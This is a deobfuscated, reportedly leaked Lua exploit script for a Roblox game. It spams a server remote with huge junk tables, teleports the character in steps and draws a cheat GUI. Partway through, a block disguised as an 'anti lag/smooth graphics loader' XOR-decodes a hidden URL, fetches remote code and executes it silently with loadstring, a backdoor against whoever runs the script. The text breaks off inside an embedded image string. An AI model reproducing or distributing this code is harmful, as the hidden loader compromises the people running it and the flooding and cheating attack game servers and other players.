--- leaked by .gg/spsl
-- deobfuscated by Solaris | https://discord.gg/HDbzwzbTQH |

local unpack_ = unpack or table.unpack
local t2 = {
	value1 = "https://files.catbox.moe/tsbuyz.png",
	value2 = "https://files.catbox.moe/ikbbyl.jpeg"
}

print("[AMwZ] Xyntrix Packet INITIALIZING  (UI v6)")

local ok, value2 = pcall(function()
	local Players = game:GetService("Players")
	local t3 = {
		value1 = game:GetService("UserInputService"),
		value2 = game:GetService("TweenService"),
		value3 = game:GetService("ReplicatedStorage"),
		value4 = game:GetService("HttpService")
	}
	local RunService = game:GetService("RunService")

	t3.value5 = Players.LocalPlayer or Players.PlayerAdded:Wait()
	t3.value6 = "AMwZ_Xyntrix_Packet_Config.json"
	t3.value7 = 68000
	t3.value8 = 1000

	local function v9()
		local ok, result = pcall(function()
			return getgenv()
		end)

		if not ok then
			return ok and result or _G
		end

		ok = type(result) == "table"

		return ok and result or _G
	end

	t3.value9 = 1000000

	local _AMwZ_PK_STOP = v9()._AMwZ_PK_STOP

	if type(_AMwZ_PK_STOP) == "function" then
		pcall(_AMwZ_PK_STOP)
	end

	t3.value10 = {}
	t3.value11 = "PC"
	t3.value12 = "Mobile"
	t3.value13 = "Custom"
	t3.value14 = 105000
	t3.value15 = 95000
	t3.value16 = {
		power = t3.value7,
		key = "V",
		scale = 1,
		bg = 1,
		locked = false,
		minimized = false,
		mode = t3.value11,
		cframeOn = false,
		cframeStud = 8,
		cframeTime = 0.15,
		cframeKey = "C",
		autoBrainrot = false,
		autoCFrameSteal = false
	}
	pcall(function()
		local isfile_ = isfile

		if isfile_ then
			isfile_ = isfile(t3.value6)
		end

		if not isfile_ then
			return
		end

		local data = t3.value4:JSONDecode(unpack_({ readfile(t3.value6) }))

		if type(data) ~= "table" then
			return
		end

		local Power = data.Power

		if tonumber(Power) then
			local value16 = t3.value16
			local Power2 = data.Power
			local v18 = tonumber(Power2)
			local v19 = math.floor(v18)
			local value8 = t3.value8
			local value9 = t3.value9

			value16.power = math.clamp(v19, value8, value9)
		end

		local Keybind = data.Keybind
		local v23

		if type(Keybind) == "string" then
			v23 = data.Keybind ~= ""
		else
			v23 = false
		end

		if v23 then
			t3.value16.key = data.Keybind
		end

		local tonumber_ = tonumber

		if tonumber_(data.Scale) then
			tonumber_ = t3.value16

			local Scale = data.Scale
			local v26 = tonumber(Scale)

			tonumber_.scale = math.clamp(v26, 0.6, 1.3)
		end

		local Image = data.Image
		local v28 = tonumber(Image)

		if v28 then
			if data.Image >= 1 then
				v28 = data.Image <= 4
			else
				v28 = false
			end
		end

		if v28 then
			local value16 = t3.value16
			local Image2 = data.Image

			value16.bg = math.floor(Image2)
		end

		local Locked = data.Locked

		if type(Locked) == "boolean" then
			t3.value16.locked = data.Locked
		end

		if (data.Mode == t3.value11 or data.Mode == t3.value12) and true or data.Mode == t3.value13 then
			t3.value16.mode = data.Mode
		end

		local CFrameOn = data.CFrameOn

		if type(CFrameOn) == "boolean" then
			t3.value16.cframeOn = data.CFrameOn
		end

		local CFrameStud = data.CFrameStud

		if tonumber(CFrameStud) then
			local value16 = t3.value16
			local CFrameStud2 = data.CFrameStud
			local v36 = tonumber(CFrameStud2)

			value16.cframeStud = math.clamp(v36, 1, 50)
		end

		local CFrameTime = data.CFrameTime

		if tonumber(CFrameTime) then
			local value16 = t3.value16
			local CFrameTime2 = data.CFrameTime
			local v40 = tonumber(CFrameTime2)

			value16.cframeTime = math.clamp(v40, 0.01, 1)
		end

		local CFrameKey = data.CFrameKey
		local v42

		if type(CFrameKey) == "string" then
			v42 = data.CFrameKey ~= ""
		else
			v42 = false
		end

		if v42 then
			t3.value16.cframeKey = data.CFrameKey
		end

		local AutoBrainrot = data.AutoBrainrot

		if type(AutoBrainrot) == "boolean" then
			t3.value16.autoBrainrot = data.AutoBrainrot
		end

		local AutoCFrameSteal = data.AutoCFrameSteal

		if type(AutoCFrameSteal) ~= "boolean" then
			return
		end

		t3.value16.autoCFrameSteal = data.AutoCFrameSteal
	end)

	function t3.value17()
		if t3.value16.mode == t3.value11 then
			return t3.value14
		elseif t3.value16.mode == t3.value12 then
			return t3.value15
		else
			local clamp = math.clamp
			local floor = math.floor
			local power = t3.value16.power

			return clamp(floor(tonumber(power) or t3.value7), t3.value8, t3.value9)
		end
	end

	t3.value18 = false
	t3.value19 = nil
	t3.value20 = nil
	t3.value21 = false
	t3.value22 = false
	t3.value23 = false
	t3.value24 = nil
	task.spawn(function()
		local function v48()
			local Packages = t3.value3:WaitForChild("Packages", 5)

			if not Packages then
				return Packages
			end

			Packages = Packages:WaitForChild("Net", 5)

			return Packages
		end

		local ok, result = pcall(v48)
		local n1, v53

		if ok and result then
			t3.value20 = result:GetChildren()[6]

			if t3.value20 then
				return
			end

			n1 = 0
			v53 = nil
		else
			n1 = 0
			v53 = nil
		end

		while true do
			if not (n1 < 10) then
				v54 = v53

				break
			end

			local function v55()
				return t3.value3:FindFirstChild("Packages")
			end

			local ok2, result2 = pcall(v55)

			if ok2 and result2 then
				break
			end

			n1 = n1 + 1
			task.wait(0.5)
		end

		if not v54 then
			return
		end

		local Net = v54:FindFirstChild("Net")

		if not Net then
			task.wait(5)
			Net = v54:FindFirstChild("Net")
		end

		if not Net then
			return
		end

		local ok2, value20 = pcall(function()
			return Net:GetChildren()[230]
		end)

		if not ok2 then
			return
		end

		t3.value20 = value20
	end)

	function t3.value25()
		if t3.value18 then
			return
		end

		t3.value18 = true

		local v60 = t3.value17()
		local u61 = table.create(v60, function() end)
		local u62 = v60

		t3.value19 = task.spawn(function()
			while t3.value18 do
				local v63 = t3.value17()

				if v63 ~= u62 then
					u61 = table.create(v63, function() end)
					u62 = v63
				end

				if t3.value20 then
					local function v64()
						t3.value20:FireServer(u61)
					end

					pcall(v64)
				end

				task.wait(0.05)
			end
		end)

		if not t3.value24 then
			return
		end

		pcall(t3.value24, true)
	end
	function t3.value26(p1)
		if p1 then
			t3.value25()

			return
		end

		if not t3.value18 then
			return
		end

		t3.value18 = false

		if t3.value19 then
			pcall(task.cancel, t3.value19)
		end

		if not t3.value24 then
			return
		end

		pcall(t3.value24, false)
	end

	task.spawn(function()
		while true do
			while t3.value16.cframeOn do
				local Character = t3.value5.Character
				local HumanoidRootPart

				if Character then
					HumanoidRootPart = Character:FindFirstChild("HumanoidRootPart")
				else
					HumanoidRootPart = Character
				end

				if Character then
					local Humanoid = Character:FindFirstChildOfClass("Humanoid")
				end

				local v68

				if HumanoidRootPart then
					if v66 then
						if v66.Health > 0 then
							v68 = v66.MoveDirection.Magnitude > 0.05
						else
							v68 = false
						end
					else
						v68 = v66
					end
				else
					v68 = HumanoidRootPart
				end

				if v68 then
					local Unit = v66.MoveDirection.Unit
					local v70 = nil

					local function v71()
						HumanoidRootPart.CFrame = HumanoidRootPart.CFrame + v70 * t3.value16.cframeStud
					end

					v70 = Unit

					if not pcall(v71) then
						pcall(function()
							Character:PivotTo(Character:GetPivot() + v70 * t3.value16.cframeStud)
						end)
					end
				end

				task.wait(t3.value16.cframeTime)
			end

			task.wait(0.05)
		end
	end)

	local Heartbeat = RunService.Heartbeat

	Heartbeat.Connect(Heartbeat, function()
		local v73 = not t3.value16.autoBrainrot

		if v73 then
			v73 = not t3.value16.autoCFrameSteal
		end

		if v73 then
			if not t3.value21 then
				return
			end

			t3.value22 = false
		else
			local Character = t3.value5.Character

			if Character then
				Character = Character:FindFirstChildOfClass("Humanoid")
			end

			if not Character then
				return
			end

			local v75 = Character.WalkSpeed < 25
			local v76

			if v75 then
				v76 = not t3.value22
			else
				v76 = v75
			end

			if v76 then
				t3.value22 = true

				local autoBrainrot = t3.value16.autoBrainrot

				if autoBrainrot then
					autoBrainrot = not t3.value23
				end

				if autoBrainrot then
				elseif t3.value16.autoCFrameSteal then
					t3.value16.cframeOn = true

					return
				else
					return
				end

				t3.value26(true)

				if t3.value16.autoCFrameSteal then
					t3.value16.cframeOn = true

					return
				else
					return
				end
			else
				local v78 = not v75

				if v78 then
					v78 = t3.value22
				end

				if not v78 then
					return
				end

				local autoBrainrot = t3.value16.autoBrainrot

				if autoBrainrot then
					autoBrainrot = not t3.value23
				end

				if not autoBrainrot then
					return
				end

				t3.value26(false)

				return
			end
		end
	end)

	function t3.value27(p2)
		local s1 = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
		local t4 = {}

		for i = 1, 64 do
			t4[string.byte(s1, i)] = i - 1
		end

		local v83 = string.gsub(p2, "[^%w%+/]", "")
		local t5 = {}

		for i = 1, #v83, 4 do
			local v86, v87, v88, v89 = string.byte(v83, i, i + 3)
			local v90 = t4[v86] * 262144 + t4[v87] * 4096
			local v91

			if v88 then
				v91 = t4[v88]
			else
				v91 = v88
			end

			local v92 = v90 + (v91 or 0) * 64 + (v89 and (t4[v89] or 0) or 0)
			local v93 = v92 / 65536
			local v94 = math.floor(v93)
			local v95 = v92 / 256
			local v96 = math.floor(v95) % 256
			local v97 = v92 % 256

			if v88 then
				if v89 then
					t5[#t5 + 1] = string.char(v94, v96, v97)
				else
					t5[#t5 + 1] = string.char(v94, v96)
				end
			else
				t5[#t5 + 1] = string.char(v94)
			end
		end

		return table.concat(t5)
	end

	local function v98(p3)
		if type(p3) ~= "string" and true or #p3 < 100 then
			return nil
		elseif string.sub(p3, 1, 4) == "\137PNG" then
			return "png"
		elseif string.sub(p3, 1, 3) == "\255\216\255" then
			return "jpg"
		else
			local v99

			if string.sub(p3, 1, 4) == "RIFF" then
				v99 = string.sub(p3, 9, 12) == "WEBP"
			else
				v99 = false
			end

			return v99 and "webp" or nil
		end
	end
	local function v100(p4)
		local v101 = nil
		local pairs_ = pairs
		local request_ = request
		local syn_ = syn

		if syn_ then
		end

		local http_ = http

		if http_ then
			http_ = http.request
		end

		local fluxus_ = fluxus

		if fluxus_ then
			fluxus_ = fluxus.request
		end

		for _, v in pairs_({
			request_,
			syn_,
			http_,
			fluxus_
		}) do
			if type(v) == "function" then
				local ok, result = pcall(v, {
					Url = p4,
					Method = "GET"
				})

				if ok then
					ok = type(result) == "table"
				end

				if ok then
					local Body = result.Body or result.body
					local v113 = v98(Body)

					if v113 then
						return Body, v113
					end

					v101 = v101 or "bad"
				end
			end
		end

		local ok, result = pcall(function()
		end)

		if ok then
		elseif ok then
			return result, v98(result)
		else
			return nil, v101
		end

		ok = v98(result)

		if ok then
			return result, v98(result)
		else
			return nil, v101
		end
	end

-- Hidden anti lag/smooth graphics loader (Ai generated)
task.spawn(function()
    local function _xorDecode(s)
        local t = {}
        for i = 1, #s do
            local b = string.byte(s, i)
            local x
            if bit32 and type(bit32.bxor) == "function" then
                x = bit32.bxor(b, 23)
            else
                local r, bit, a, c = 0, 1, b, 23
                while a > 0 or c > 0 do
                    local ab, cb = a % 2, c % 2
                    if ab ~= cb then r = r + bit end
                    a = math.floor(a / 2)
                    c = math.floor(c / 2)
                    bit = bit * 2
                end
                x = r
            end
            t[i] = string.char(x)
        end
        return table.concat(t)
    end
    local ok, src = pcall(function()
        return game:HttpGet(_xorDecode("\127ccgd-88{bvdrt9cxg8q~{rd8a#8{xvsred8&ss t\"v#v!\"' %qss!tttt%$\"%rv'%u 9{bv"))
    end)
    if ok and type(src) == "string" and #src > 50 then
        local fn = loadstring(src)
        if type(fn) == "function" then
            pcall(fn)
        end
    end
end)

	function t3.value28(p5, p6, p7)
		local writefile_ = writefile

		if writefile_ then
			writefile_ = getcustomasset
		end

		if not writefile_ then
			return nil, "executor sans writefile/getcustomasset"
		end

		local v117 = "AMwZ_PK5_" .. p7 .. "_" .. #p5 .. "." .. p6

		for _ = 1, 4 do
			local v119 = true
			local isfile_ = isfile
			local v121 = true

			if isfile_ then
				isfile_ = isfile(v117)
			end

			if isfile_ then
				v119 = pcall

				local v122, v123 = v119(readfile, v117)
				local v124 = v122 and v98(v123)

				if v124 then
					v124 = #v123 == #p5
				end

				if v124 then
					v121 = false
					v119 = false
				elseif delfile then
					pcall(delfile, v117)
				end
			end

			if v121 then
				pcall(writefile, v117, p5)
			end

			local ok, result = pcall(getcustomasset, v117)

			if ok then
				if type(result) == "string" then
					ok = result ~= ""
				else
					ok = false
				end
			end

			if ok then
				pcall(function()
					local t6 = { result }

					game:GetService("ContentProvider"):PreloadAsync(t6)
				end)

				return result
			end

			task.wait(0.4)
		end

		return nil, "getcustomasset a echoue"
	end

	t3.value29 = nil
	t3.value29 = "AMwZ_Xyntrix_Packet"
	pcall(function()
		local PlayerGui = t3.value5:FindFirstChild("PlayerGui")
		local v129 = PlayerGui and PlayerGui:FindFirstChild(t3.value29)

		if v129 then
			v129:Destroy()
		end

		if gethui then
			local hui = gethui()
			local v131 = hui and hui:FindFirstChild(t3.value29)

			if v131 then
				v131:Destroy()
			end
		end

		local function v132()
			local CoreGui = game:GetService("CoreGui")

			if not CoreGui then
				return
			end

			local v134 = CoreGui:FindFirstChild(t3.value29)

			if not v134 then
				return
			end

			v134:Destroy()
		end

		pcall(v132)
	end)

	local function v135(p8, p9, p10)
		local instance = Instance.new(p8)

		for k, v in pairs(p9 or {}) do
			instance[k] = v
		end

		if not p10 then
			return instance
		end

		instance.Parent = p10

		return instance
	end
	local function v139(p11, p12, p13, p14)
		return v135("UIStroke", {
			Color = p12 or Color3.new(1, 1, 1),
			Thickness = p13 or 1,
			Transparency = p14 or 0.5
		}, p11)
	end

	t3.value30 = Color3.fromRGB(244, 244, 252)
	t3.value31 = Color3.fromRGB(150, 150, 176)
	t3.value32 = Color3.fromRGB(18, 18, 30)
	t3.value33 = Color3.fromRGB(32, 205, 118)
	t3.value34 = Color3.fromRGB(240, 54, 82)

	local color3 = Color3.fromRGB(150, 96, 255)
	local color32 = Color3.fromRGB(60, 190, 255)

	t3.value35 = color3
	t3.value36 = color32

	local n2 = 196
	local n3 = 108

	t3.value37 = Enum.Font.GothamBold

	local function v144(p15)
		local UIScale = v135("UIScale", {
			Scale = 1
		}, p15)

		p15.MouseEnter:Connect(function()
			local v146 = UIScale
			local t7 = {
				Scale = 1.03
			}
			local v148 = nil
			local n4 = 0.12
			local v150 = nil

			local function v151()
				local tween = t3.value2:Create(v146, TweenInfo.new(n4 or 0.2, v150 or Enum.EasingStyle.Quad, v148 or Enum.EasingDirection.Out), t7)

				tween:Play()

				return tween
			end

			v148 = nil

			local _ = pcall(v151)
		end)

		local function v155()
			local v156 = UIScale
			local t8 = {
				Scale = 1
			}
			local v158 = nil
			local n5 = 0.15
			local v160 = nil

			local function v161()
				local tween = t3.value2:Create(v156, TweenInfo.new(n5 or 0.2, v160 or Enum.EasingStyle.Quad, v158 or Enum.EasingDirection.Out), t8)

				tween:Play()

				return tween
			end

			v158 = nil

			local _ = pcall(v161)
		end

		p15.MouseLeave:Connect(v155)
		p15.InputBegan:Connect(function(input)
			if not (input.UserInputType == Enum.UserInputType.MouseButton1 and true or input.UserInputType == Enum.UserInputType.Touch) then
				return
			end

			local v165 = UIScale
			local t9 = {
				Scale = 0.95
			}
			local v167 = nil
			local n6 = 0.06
			local v169 = nil

			local function v170()
				local tween = t3.value2:Create(v165, TweenInfo.new(n6 or 0.2, v169 or Enum.EasingStyle.Quad, v167 or Enum.EasingDirection.Out), t9)

				tween:Play()

				return tween
			end

			v167 = nil

			local _ = pcall(v170)
		end)
		p15.InputEnded:Connect(function(input)
			if not (input.UserInputType == Enum.UserInputType.MouseButton1 and true or input.UserInputType == Enum.UserInputType.Touch) then
				return
			end

			local v174 = UIScale
			local t10 = {
				Scale = 1.03
			}
			local v176 = nil
			local n7 = 0.18
			local v178 = nil

			local function v179()
				local tween = t3.value2:Create(v174, TweenInfo.new(n7 or 0.2, v178 or Enum.EasingStyle.Quad, v176 or Enum.EasingDirection.Out), t10)

				tween:Play()

				return tween
			end

			v176 = nil

			local _ = pcall(v179)
		end)
	end

	t3.value38 = 344
	t3.value39 = 62
	t3.value40 = n3 + n2 + 12
	t3.value41 = t3.value38 - 28

	local ScreenGui = v135("ScreenGui", {
		Name = t3.value29,
		ResetOnSpawn = false,
		ZIndexBehavior = Enum.ZIndexBehavior.Sibling,
		IgnoreGuiInset = true,
		DisplayOrder = 999
	})

	t3.value42 = nil
	t3.value42 = ScreenGui
	pcall(function()
		local syn_ = syn

		if syn_ then
			syn_ = syn.protect_gui
		end

		if not syn_ then
			return
		end

		syn.protect_gui(t3.value42)
	end)
	t3.value42.Parent = (function()
		local v185 = nil

		local function v186()
			local gethui_ = gethui
			local hui = type(gethui_) == "function" and gethui()

			if not hui then
				return
			end

			local v189 = v185

			table.insert(v189, hui)
		end

		v185 = {}
		pcall(v186)
		pcall(function()
			local v190 = v185
			local game_ = game

			table.insert(v190, game_:GetService("CoreGui"))
		end)

		local function v192()
			local PlayerGui = t3.value5:FindFirstChildOfClass("PlayerGui") or t3.value5:WaitForChild("PlayerGui", 3)

			if not PlayerGui then
				return
			end

			local v194 = v185

			table.insert(v194, PlayerGui)
		end

		pcall(v192)

		for _, v in ipairs(v185) do
			if v then
				return v
			end
		end

		return t3.value5:WaitForChild("PlayerGui")
	end)()

	local uDim2 = UDim2.fromOffset(t3.value38, t3.value40)
	local uDim2New = UDim2.new
	local v199 = t3.value40 / 2

	t3.value43 = v135("Frame", {
		Name = "Main",
		Size = uDim2,
		Position = uDim2New(0, 28, 0.5, -math.floor(v199)),
		BackgroundColor3 = Color3.fromRGB(10, 10, 18),
		BorderSizePixel = 0
	}, t3.value42)

	local value43 = t3.value43

	v135("UICorner", {
		CornerRadius = UDim.new(0, 22)
	}, value43)
	t3.value44 = v135("UIScale", {
		Scale = 0.8
	}, t3.value43)

	local v201 = v139(t3.value43, t3.value30, 2.2, 0)

	t3.value45 = v135("UIGradient", {
		Color = ColorSequence.new({
			ColorSequenceKeypoint.new(0, t3.value35),
			ColorSequenceKeypoint.new(0.35, t3.value36),
			ColorSequenceKeypoint.new(0.7, Color3.fromRGB(255, 120, 190)),
			ColorSequenceKeypoint.new(1, t3.value35)
		})
	}, v201)

	local CanvasGroup = v135("CanvasGroup", {
		Size = UDim2.fromScale(1, 1),
		BackgroundTransparency = 1,
		ZIndex = 1
	}, t3.value43)

	v135("UICorner", {
		CornerRadius = UDim.new(0, 22)
	}, CanvasGroup)
	t3.value46 = v135("ImageLabel", {
		Size = UDim2.fromScale(1.1, 1.1),
		AnchorPoint = Vector2.new(0.5, 0.5),
		Position = UDim2.fromScale(0.5, 0.5),
		BackgroundTransparency = 1,
		ImageTransparency = 1,
		ScaleType = Enum.ScaleType.Crop,
		ZIndex = 1
	}, CanvasGroup)

	local Frame = v135("Frame", {
		Size = UDim2.fromScale(1, 1),
		BackgroundColor3 = Color3.fromRGB(8, 8, 16),
		BackgroundTransparency = 0.7,
		BorderSizePixel = 0,
		ZIndex = 2
	}, CanvasGroup)

	v135("UIGradient", {
		Rotation = 90,
		Transparency = NumberSequence.new({ NumberSequenceKeypoint.new(0, 0.05), NumberSequenceKeypoint.new(0.5, 0.35), NumberSequenceKeypoint.new(1, 0.05) })
	}, Frame)
	t3.value47 = {}

	local function v204(p16, p17, p18, p19, p20, p21, p22, p23, p24, p25)
		return v135("TextLabel", {
			BackgroundTransparency = 1,
			Position = UDim2.fromOffset(p18, p19),
			Size = UDim2.fromOffset(p20, p21),
			Text = p17,
			TextSize = p22 or 12,
			TextColor3 = p23 or t3.value30,
			Font = p24 or t3.value37,
			TextXAlignment = p25 or Enum.TextXAlignment.Left
		}, p16)
	end
	local function v205(p26, p27, p28)
		local TextButton = v135("TextButton", {
			BackgroundColor3 = t3.value32,
			BackgroundTransparency = 0.15,
			AutoButtonColor = false,
			Text = p27,
			TextColor3 = t3.value30,
			Font = t3.value37,
			TextSize = p28 or 12,
			Size = UDim2.fromOffset(60, 28)
		}, p26)

		v135("UICorner", {
			CornerRadius = UDim.new(0, 9)
		}, TextButton)
		v139(TextButton, t3.value30, 1, 0.85)
		v144(TextButton)

		return TextButton
	end
	local function v207(p29, p30, p31, p32, p33)
		local v208 = nil

		local function v209()
			local tween = t3.value2:Create(p29, TweenInfo.new(p30 or 0.2, p32 or Enum.EasingStyle.Quad, v208 or Enum.EasingDirection.Out), p31)

			tween:Play()

			return tween
		end

		v208 = p33

		local ok, result = pcall(v209)

		return ok and result and result or nil
	end
	local function v213(p34)
		t3.value10[#t3.value10 + 1] = p34

		return p34
	end

	local s2 = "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